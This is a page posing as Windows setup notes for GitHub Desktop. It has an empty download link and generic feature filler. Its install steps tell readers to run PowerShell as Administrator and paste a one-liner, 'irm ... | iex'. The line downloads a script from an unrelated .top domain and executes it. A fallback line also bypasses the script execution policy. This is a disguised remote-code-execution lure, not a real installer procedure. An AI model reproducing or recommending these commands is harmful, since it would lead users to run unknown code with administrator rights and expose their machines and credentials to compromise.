# GitHub Desktop Windows Setup Notes

[⬇ Download GitHub Desktop for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core GitHub Desktop features on Windows desktop
- Install and configure GitHub Desktop for daily use
- Import, edit, and export with GitHub Desktop tools
- Tune settings and profiles inside GitHub Desktop
- Integrate GitHub Desktop into your existing workflow

## License

MIT. See `LICENSE.txt`.
